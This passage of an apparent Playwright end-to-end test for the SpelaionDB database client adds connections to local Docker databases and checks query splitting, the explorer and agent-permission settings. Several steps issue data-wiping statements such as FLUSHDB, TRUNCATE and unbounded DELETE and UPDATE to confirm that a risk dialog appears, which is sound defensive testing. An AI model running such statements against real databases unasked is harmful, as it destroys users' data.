  // The tab's database is chosen above the editor, never with SELECT.
  await replaceQuery(panel, "SELECT 1");
  await run(panel);
  await panel.getByText(/choose the database above the editor/).first().waitFor();
  // The guard asks from the command.
  await replaceQuery(panel, "FLUSHDB");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "FLUSHDB");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  // The explorer lists database 0's keys; opening one runs a bounded command of its type.
  await page.locator('.connection-row:has-text("Redis (Docker)") .twisty').click();
  await page.getByRole("dialog").getByText("Password for Redis (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  const redisSchema = page.getByRole("button", { name: "Expand or collapse schema 0", exact: true });
  if ((await redisSchema.getAttribute("aria-expanded")) !== "true") await redisSchema.click();
  const keysFolder = redisSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Keys", exact: true });
  if ((await keysFolder.getAttribute("aria-expanded")) !== "true") await keysFolder.click();
  const tabsBeforeKey = await page.getByRole("tab").count();
  await redisSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^spelaion:smoke/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeKey);
  const keyPanel = page.locator(".tab-panel:not([hidden])");
  await keyPanel.locator(".cm-content", { hasText: "GET spelaion:smoke" }).waitFor();
  await keyPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await shot("12a6-redis");

  step("a connection with no dialect of ours says its SQL is read as standard SQL; one with its own does not (ADR-079)");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "Arrow Flight SQL" }).click();
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByText(/^Its SQL is read as standard SQL, since SpelaionDB has no dialect of its own/).waitFor();
  await shot("sdb-470-standard-reading");
  await wizard.getByRole("button", { name: "Cancel", exact: true }).click();
  await wizard.waitFor({ state: "detached" });

  step("Cassandra: a new connection, CQL split and guarded by the core, a table opened from the explorer");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "Cassandra" }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("Cassandra (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("19142");
  // The test Cassandra has no login: no password to store or ask for.
  await wizard.getByLabel("Method", { exact: true }).selectOption("none");
  assert.equal(await wizard.getByRole("tab", { name: "Session" }).count(), 0);
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  // CQL has a reading of its own in the core: no standard-SQL sentence.
  assert.equal(await wizard.getByText(/^Its SQL is read as standard SQL/).count(), 0);
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 5\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "cassandra-docker.toml"), "utf8"), /engine = "cassandra"/);
  // A batch is one statement: its semicolons stay inside it.
  panel = await newQuery("Cassandra (Docker)", [
    "CREATE KEYSPACE IF NOT EXISTS spelaion_cql_smoke WITH replication = {'class': 'SimpleStrategy', 'replication_factor': 1};",
    "CREATE TABLE IF NOT EXISTS spelaion_cql_smoke.people (id int PRIMARY KEY, name text);",
    "BEGIN BATCH",
    "  INSERT INTO spelaion_cql_smoke.people (id, name) VALUES (1, 'Ana; María');",
    "APPLY BATCH;",
    "SELECT name FROM spelaion_cql_smoke.people WHERE id = 1;",
  ].join("\n"));
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  assert.equal(await panel.getByText(/^Could not load completion metadata/).count(), 0);
  // The keyspace is chosen above the editor, never with USE.
  await replaceQuery(panel, "USE system;");
  await run(panel);
  await panel.getByText(/choose the keyspace above the editor/).first().waitFor();
  // The guard reads CQL with its own lists.
  await replaceQuery(panel, "TRUNCATE spelaion_cql_smoke.people;");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "TRUNCATE spelaion_cql_smoke.people");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  // A table opens with the core's bounded statement, not the table data tab.
  await page.locator('.connection-row:has-text("Cassandra (Docker)") .twisty').click();
  const cassandraSchema = page.getByRole("button", { name: "Expand or collapse schema spelaion_cql_smoke", exact: true });
  if ((await cassandraSchema.getAttribute("aria-expanded")) !== "true") await cassandraSchema.click();
  const cassandraTables = cassandraSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Tables", exact: true });
  if ((await cassandraTables.getAttribute("aria-expanded")) !== "true") await cassandraTables.click();
  const tabsBeforeTable = await page.getByRole("tab").count();
  await cassandraSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^people/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeTable);
  const tablePanel = page.locator(".tab-panel:not([hidden])");
  await tablePanel.locator(".cm-content", { hasText: "SELECT * FROM spelaion_cql_smoke.people LIMIT 200" }).waitFor();
  await tablePanel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await shot("12a7-cassandra");
  // The query ends in a word, which may open the completion list as it is typed: the next
  // dialog must not find it on top (the editor closes it when it loses focus).

  step("Firebird: a new connection, SET TERM and EXECUTE BLOCK split by the core, a guarded block, a table paged with OFFSET … FETCH");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  const firebirdCard = wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^Firebird$/ }) });
  // A running statement cannot be cancelled yet (SDB-547): its card says so.
  await firebirdCard.locator(".engine-card-soon", { hasText: "A running query cannot be cancelled yet" }).waitFor();
  await firebirdCard.click();
  await wizard.getByLabel("Name", { exact: true }).fill("Firebird (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("13150");
  await wizard.getByLabel("Database", { exact: true }).fill("/var/lib/firebird/data/spelaion.fdb");
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  // Its read barrier lets a sequence move on through a function: the safety section says so.
  await wizard.getByText(/^Read-only mode and agents read in a read-only transaction/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · .*5\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "firebird-docker.toml"), "utf8"), /engine = "firebird"/);
  // SET TERM is the client's; the block keeps the semicolons of its body.
  panel = await newQuery("Firebird (Docker)", [
    "RECREATE TABLE SMOKE_FB (ID INTEGER NOT NULL PRIMARY KEY, NAME VARCHAR(20));",
    "SET TERM ^ ;",
    "EXECUTE BLOCK AS BEGIN INSERT INTO SMOKE_FB VALUES (1, 'a;b'); INSERT INTO SMOKE_FB VALUES (2, 'c'); END^",
    "SET TERM ; ^",
    "SELECT NAME FROM SMOKE_FB ORDER BY ID;",
  ].join("\n"));
  await run(panel);
  await page.getByRole("dialog").getByText("Password for Firebird (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "2 rows" }).waitFor();
  // Its one schema is `default`; the table opens on a page the core writes with OFFSET … FETCH.
  // The explorer opens a session of its own, which asks for the password again: it is not saved.
  await page.locator('.connection-row:has-text("Firebird (Docker)") .twisty').click();
  await page.getByRole("dialog").getByText("Password for Firebird (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  const firebirdSchema = page.getByRole("button", { name: "Expand or collapse schema default", exact: true });
  if ((await firebirdSchema.getAttribute("aria-expanded")) !== "true") await firebirdSchema.click();
  const firebirdTables = firebirdSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Tables", exact: true });
  if ((await firebirdTables.getAttribute("aria-expanded")) !== "true") await firebirdTables.click();
  await firebirdSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse SMOKE_FB", exact: true }).locator(".label").dblclick();
  await page.locator(".tabbar .tab.active", { hasText: "SMOKE_FB" }).waitFor();
  await page.locator(".tab-panel:not([hidden]) .table-range", { hasText: /rows 1–2/ }).waitFor();
  await shot("12a8-firebird");
  // A block that deletes every row asks first, as the guard reads PSQL.
  panel = await newQuery("Firebird (Docker)", "EXECUTE BLOCK AS BEGIN DELETE FROM SMOKE_FB; END");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "EXECUTE BLOCK AS BEGIN DELETE FROM SMOKE_FB; END");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });

  // testing/docker's `orientdb` is in the `warehouse` profile: start it for this step
  // (`docker compose -f testing/docker/compose.yaml up -d --wait orientdb`).
  step("OrientDB: a new connection, a script split by the core, BEGIN refused, a guarded delete, a class opened from the explorer");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  const orientdbCard = wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^OrientDB$/ }) });
  // Its HTTP API cannot cancel a running statement: the card says so.
  await orientdbCard.locator(".engine-card-soon", { hasText: "A running query cannot be cancelled" }).waitFor();
  await orientdbCard.click();
  await wizard.getByLabel("Name", { exact: true }).fill("OrientDB (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("12480");
  await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
  await wizard.getByText(/^One database per connection, read through its HTTP port/).waitFor();
  await wizard.getByLabel("User", { exact: true }).fill("admin");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · OrientDB 3\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "orientdb-docker.toml"), "utf8"), /engine = "orientdb"/);
  // `--` is no comment in OrientDB's SQL, `/* */` is; a `;` inside a string stays in it.
  panel = await newQuery("OrientDB (Docker)", [
    "CREATE CLASS SmokeNode IF NOT EXISTS EXTENDS V;",
    "CREATE VERTEX SmokeNode SET name = 'a;b';",
    "/* one row, however many runs came before */",
    "SELECT name FROM SmokeNode WHERE name = 'a;b' LIMIT 1",
  ].join("\n"));
  await run(panel);
  await page.getByRole("dialog").getByText("Password for OrientDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  // Each statement is a request of its own: a transaction on its own is refused, never sent.
  await replaceQuery(panel, "BEGIN");
  await run(panel);
  await panel.getByText(/is not run here: each OrientDB statement is sent in a request of its own/).first().waitFor();
  // The guard reads OrientDB's own statements.
  await replaceQuery(panel, "DELETE VERTEX SmokeNode");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "DELETE VERTEX SmokeNode");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  // The database is the one schema; a vertex class opens with a bounded SELECT.
  await page.locator('.connection-row:has-text("OrientDB (Docker)") .twisty').click();
  await page.getByRole("dialog").getByText("Password for OrientDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  const orientdbSchema = page.getByRole("button", { name: "Expand or collapse schema spelaion", exact: true });
  if ((await orientdbSchema.getAttribute("aria-expanded")) !== "true") await orientdbSchema.click();
  const orientdbClasses = orientdbSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Tables", exact: true });
  if ((await orientdbClasses.getAttribute("aria-expanded")) !== "true") await orientdbClasses.click();
  const tabsBeforeClass = await page.getByRole("tab").count();
  await orientdbSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^SmokeNode/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeClass);
  const classPanel = page.locator(".tab-panel:not([hidden])");
  await classPanel.locator(".cm-content", { hasText: "SELECT FROM `SmokeNode` LIMIT 200" }).waitFor();
  await classPanel.locator(ROWS, { hasText: /\d+ rows?/ }).waitFor();
  await shot("12a9-orientdb");

  step("Couchbase: a new connection, SQL++ split by the core, BEGIN WORK refused, a guarded update, a collection opened from the explorer (SDB-332)");
  // It needs testing/docker's `couchbase` (the `warehouse` profile) started.
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^Couchbase$/ }) }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("Couchbase (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("18093");
  await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
  await wizard.getByText(/^One statement per request to the cluster's Query Service/).waitFor();
  await wizard.getByLabel("User", { exact: true }).fill("Administrator");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · Couchbase Server 8\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "couchbase-docker.toml"), "utf8"), /engine = "couchbase"/);
  // `--` is a comment, `#` is not; a `;` inside a string stays in it. Read by its key, which
  // sees the write at once (a collection without an index sees it a moment later).
  panel = await newQuery("Couchbase (Docker)", [
    "-- one document; its name holds a `;`",
    "UPSERT INTO spelaion._default._default (KEY, VALUE) VALUES ('smoke1', {'name': 'a;b'});",
    "SELECT META(d).id AS id, d.name FROM spelaion._default._default AS d USE KEYS 'smoke1'",
  ].join("\n"));
  await run(panel);
  await page.getByRole("dialog").getByText("Password for Couchbase (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  // Each statement is a request of its own: a transaction is refused, never sent.
  await replaceQuery(panel, "BEGIN WORK");
  await run(panel);
  await panel.getByText(/is not run here: each Couchbase statement is sent in a request of its own/).first().waitFor();
  // The guard reads SQL++'s own statements: an UPDATE without WHERE or USE KEYS changes all.
  await replaceQuery(panel, "UPDATE spelaion._default._default SET smoke = true");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "UPDATE spelaion._default._default SET smoke = true");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  // Each scope is a schema, `bucket.scope`; a collection opens with a bounded SELECT, its key
  // first.
  await page.locator('.connection-row:has-text("Couchbase (Docker)") .twisty').click();
  await page.getByRole("dialog").getByText("Password for Couchbase (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  const couchbaseScope = page.getByRole("button", { name: "Expand or collapse schema spelaion._default", exact: true });
  if ((await couchbaseScope.getAttribute("aria-expanded")) !== "true") await couchbaseScope.click();
  const couchbaseCollections = couchbaseScope.locator("xpath=..").getByRole("button", { name: "Expand or collapse Collections", exact: true });
  if ((await couchbaseCollections.getAttribute("aria-expanded")) !== "true") await couchbaseCollections.click();
  const tabsBeforeCollectionOpen = await page.getByRole("tab").count();
  await couchbaseScope.locator("xpath=..").locator(".leaf-row", { hasText: /^_default/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeCollectionOpen);
  const collectionOpened = page.locator(".tab-panel:not([hidden])");
  await collectionOpened.locator(".cm-content", { hasText: "SELECT META(d).id AS `META().id`, d.* FROM `spelaion`.`_default`.`_default` AS d LIMIT 200" }).waitFor();
  await collectionOpened.locator(ROWS, { hasText: /\d+ rows?/ }).waitFor();
  await shot("12aa-couchbase");

  // testing/docker's `surrealdb` is in the `documents` profile: start it for this step
  // (`docker compose -f testing/docker/compose.yaml up -d --wait surrealdb`).
  step("SurrealDB: a new connection on main/main, a transaction sent whole, USE refused, a guarded delete, the tab's picker, a table opened from the explorer (SDB-334)");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  const surrealdbCard = wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^SurrealDB$/ }) });
  // Its HTTP API cannot cancel a running statement: the card says so.
  await surrealdbCard.locator(".engine-card-soon", { hasText: "A running query cannot be cancelled" }).waitFor();
  await surrealdbCard.click();
  await wizard.getByLabel("Name", { exact: true }).fill("SurrealDB (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("18010");
  assert.equal(await wizard.getByLabel("Database", { exact: true }).getAttribute("placeholder"), "main/main");
  await wizard.getByLabel("Database", { exact: true }).fill("main/main");
  await wizard.getByText(/^Written namespace\/database/).waitFor();
  await wizard.getByLabel("User", { exact: true }).fill("root");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · SurrealDB 4\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "surrealdb-docker.toml"), "utf8"), /engine = "surrealdb"/);
  // `#` is a comment, a `;` inside a string or a regular expression stays in it, and a
  // transaction is one statement, sent whole.
  panel = await newQuery("SurrealDB (Docker)", [
    "DEFINE TABLE IF NOT EXISTS smoke_node;",
    "DEFINE DATABASE IF NOT EXISTS smoke_other;",
    "BEGIN;",
    "UPSERT smoke_node:a SET name = 'a;b';",
    "COMMIT;",
    "# one row, however many runs came before",
    "SELECT name FROM smoke_node WHERE name = /^a;b$/",
  ].join("\n"));
  await run(panel);
  await page.getByRole("dialog").getByText("Password for SurrealDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  // `USE` would last one request: refused, never sent; the tab's picker moves the session.
  await replaceQuery(panel, "USE DB smoke_other");
  await run(panel);
  await panel.getByText(/is not run here: each SurrealDB request names its namespace and database/).first().waitFor();
  const surrealdbDatabase = panel.getByLabel("Database", { exact: true });
  await page.waitForFunction((el) => !el.disabled && el.value === "main/main", await surrealdbDatabase.elementHandle());
  await surrealdbDatabase.selectOption("main/smoke_other");
  await page.waitForFunction((el) => !el.disabled && el.value === "main/smoke_other", await surrealdbDatabase.elementHandle());
  await replaceQuery(panel, "RETURN $session.db");
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  const surrealdbGrid = panel.getByRole("grid");
  await surrealdbGrid.focus();
  await surrealdbGrid.getByRole("gridcell", { name: /^Row 1, value \(.*\): smoke_other$/ }).waitFor();
  await surrealdbDatabase.selectOption("main/main");
  await page.waitForFunction((el) => !el.disabled && el.value === "main/main", await surrealdbDatabase.elementHandle());
  // The guard reads SurrealQL's own statements.
  await replaceQuery(panel, "DELETE smoke_node");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "DELETE smoke_node");
  await risk.getByRole("button", { name: "Cancel" }).click();
  await risk.waitFor({ state: "detached" });
  // The database is the one schema; a table opens with a bounded SELECT.
  await page.locator('.connection-row:has-text("SurrealDB (Docker)") .twisty').click();
  await page.getByRole("dialog").getByText("Password for SurrealDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  const surrealdbSchema = page.getByRole("button", { name: "Expand or collapse schema main", exact: true });
  if ((await surrealdbSchema.getAttribute("aria-expanded")) !== "true") await surrealdbSchema.click();
  const surrealdbTables = surrealdbSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Collections", exact: true });
  if ((await surrealdbTables.getAttribute("aria-expanded")) !== "true") await surrealdbTables.click();
  const tabsBeforeSurrealTable = await page.getByRole("tab").count();
  await surrealdbSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^smoke_node/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeSurrealTable);
  const surrealTablePanel = page.locator(".tab-panel:not([hidden])");
  await surrealTablePanel.locator(".cm-content", { hasText: "SELECT * FROM `smoke_node` LIMIT 200" }).waitFor();
  await surrealTablePanel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await shot("12a10-surrealdb");

  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
  assert.deepEqual(await wizard.getByRole("tab").allTextContents(), ["Main", "SSL", "SSH", "Kubernetes", "Session", "Options"]);
  await wizard.getByLabel("Name", { exact: true }).fill("Docker PG (wizard)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("15432");
  await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  // Passwordless logins (ADR-022): a cloud provider's token here, a client certificate in SSL.
  const authMethod = wizard.getByLabel("Method", { exact: true });
  await authMethod.selectOption("token");
  await wizard.getByLabel("Provider", { exact: true }).selectOption("googleCloudSql");
  await wizard.getByText("gcloud sql generate-login-token", { exact: false }).waitFor();
  assert.equal(await wizard.getByLabel("Password", { exact: true }).count(), 0);
  await authMethod.selectOption("password");
  // Not saving the password means "ask every time": the typed one is only used for the test
  // and never stored (not even in the keychain).
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  // The test log (ADR-032): the address is reached, the login needs the password.
  await wizard.locator(".test-result", { hasText: "Failed at step 3: Password required" }).waitFor();
  await wizard.locator(".test-log .step.ok", { hasText: "Reach 127.0.0.1:15432" }).waitFor();
  await wizard.locator(".test-log .step.failed", { hasText: "type it in the form" }).waitFor();
  await wizard.getByLabel("Password", { exact: true }).fill("wrong");
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: "Database authentication" }).waitFor();
  await wizard.locator(".test-log .step.failed", { hasText: "password authentication failed" }).waitFor();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await shot("12b-add-connection-main");
  await wizard.getByRole("tab", { name: "SSL" }).click();
  await wizard.getByLabel("TLS", { exact: true }).selectOption("require");
  await wizard.getByLabel("Client certificate (PEM)", { exact: true }).waitFor();
  await wizard.getByLabel("Client key (PEM)", { exact: true }).waitFor();
  await wizard.getByRole("tab", { name: "SSH" }).click();
  // The demo defines one tunnel; leaving the box unchecked connects directly.
  assert.equal(await wizard.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).isChecked(), false);
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByLabel("Folder", { exact: true }).fill("Wizard");
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  // Agents only read unless the user lets them write, and only on an exposed connection.
  const agentsCan = wizard.getByLabel("Agents can", { exact: true });
  assert.equal(await agentsCan.isDisabled(), true);
  await wizard.getByRole("checkbox", { name: "Expose to AI agents" }).check();
  // Three choices (ADR-071): only read, write after I approve, read and write.
  assert.deepEqual(await agentsCan.locator("option").allTextContents(), ["Only read", "Write after I approve", "Read and write"]);
  await agentsCan.selectOption("allow");
  // The warning follows what the core says the type does, not the label's text, and points at
  // the choice that asks first; that choice has no warning.
  await wizard.getByLabel("Connection type", { exact: true }).selectOption("prod");
  await wizard.getByRole("alert").filter({ hasText: "agents will be able to change its data" }).filter({ hasText: "Write after I approve" }).waitFor();
  await agentsCan.selectOption("confirm");
  await wizard.getByText("each one waits until you approve it in SpelaionDB", { exact: false }).waitFor();
  assert.equal(await wizard.getByRole("alert").filter({ hasText: "agents will be able to change its data" }).count(), 0);
  await agentsCan.selectOption("allow");
  await wizard.getByLabel("Connection type", { exact: true }).selectOption("");
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 17\./ }).waitFor();
  await shot("12c-add-connection-options");
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "Docker PG (wizard)" }).waitFor();
  const saved = readFileSync(join(userDir, "connections", "wizard", "docker-pg-wizard.toml"), "utf8");
  assert.match(saved, /secret = "prompt"/);
  assert.match(saved, /mode = "require"/);
  // New connections keep idle sessions alive (ADR-028).
  assert.match(saved, /keepalive = 300/);
  assert.match(saved, /\[mcp\]\nexposed = true\nwrites = "allow"/);
  assert.doesNotMatch(saved, /wrong|password = "/);
  assert.ok(!existsSync(join(demo, ".spelaion", "connections", "shop-copy.toml")), "personal connections stay out of the repository");

  step("Firestore: the emulator without a credential, queries read by the core, a collection opened from the explorer (SDB-336)");
  {
    // testing/docker's emulator (started by name: `up -d --wait firestore`), its smoke project
    // emptied and filled as its administrator.
    const emulator = "http://127.0.0.1:18085";
    const database = "projects/spelaion-smoke/databases/(default)";
    const admin = { authorization: "Bearer owner", "content-type": "application/json" };
    const emptied = await fetch(`${emulator}/emulator/v1/${database}/documents`, { method: "DELETE", headers: admin });
    assert.ok(emptied.ok, `the Firestore emulator answers on ${emulator}: start it with up -d --wait firestore`);
    const writes = [
      ["smoke/alice", { name: { stringValue: "Alice" }, age: { integerValue: "30" } }],
      ["smoke/bob", { name: { stringValue: "Bob" }, age: { integerValue: "15" } }],
    ].map(([path, fields]) => ({ update: { name: `${database}/documents/${path}`, fields } }));
    const written = await fetch(`${emulator}/v1/${database}/documents:commit`, { method: "POST", headers: admin, body: JSON.stringify({ writes }) });
    assert.ok(written.ok, `the emulator took the documents: ${written.status}`);
  }
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^Firestore$/ }) }).click();
  // Google's own Firestore is the default: no address, no port, no user, no TLS of the file's,
  // and its credential is a key or a token (ADR-095).
  assert.deepEqual(await wizard.getByRole("tab").allTextContents(), ["Main", "SSH", "Options"]);
  assert.equal(await wizard.getByLabel("Emulator address", { exact: true }).inputValue(), "");
  assert.equal(await wizard.getByLabel("Port", { exact: true }).count(), 0);
  assert.equal(await wizard.getByLabel("User", { exact: true }).count(), 0);
  await wizard.getByLabel("Service account key or access token", { exact: true }).waitFor();
  await wizard.getByText(/^Without an address, SpelaionDB connects to Google's own Firestore/).waitFor();
  // The emulator: its address, and nothing asked or sent.
  await wizard.getByLabel("Name", { exact: true }).fill("Firestore emulator (Docker)");
  await wizard.getByLabel("Emulator address", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("18085");
  await wizard.getByLabel("Database", { exact: true }).fill("projects/spelaion-smoke/databases/(default)");
  await wizard.getByText("The Firestore emulator takes no credential: nothing is asked or sent.").waitFor();
  assert.equal(await wizard.getByLabel("Service account key or access token", { exact: true }).count(), 0);
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · Firestore emulator/ }).waitFor();
  await shot("12a7-firestore-form");
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  {
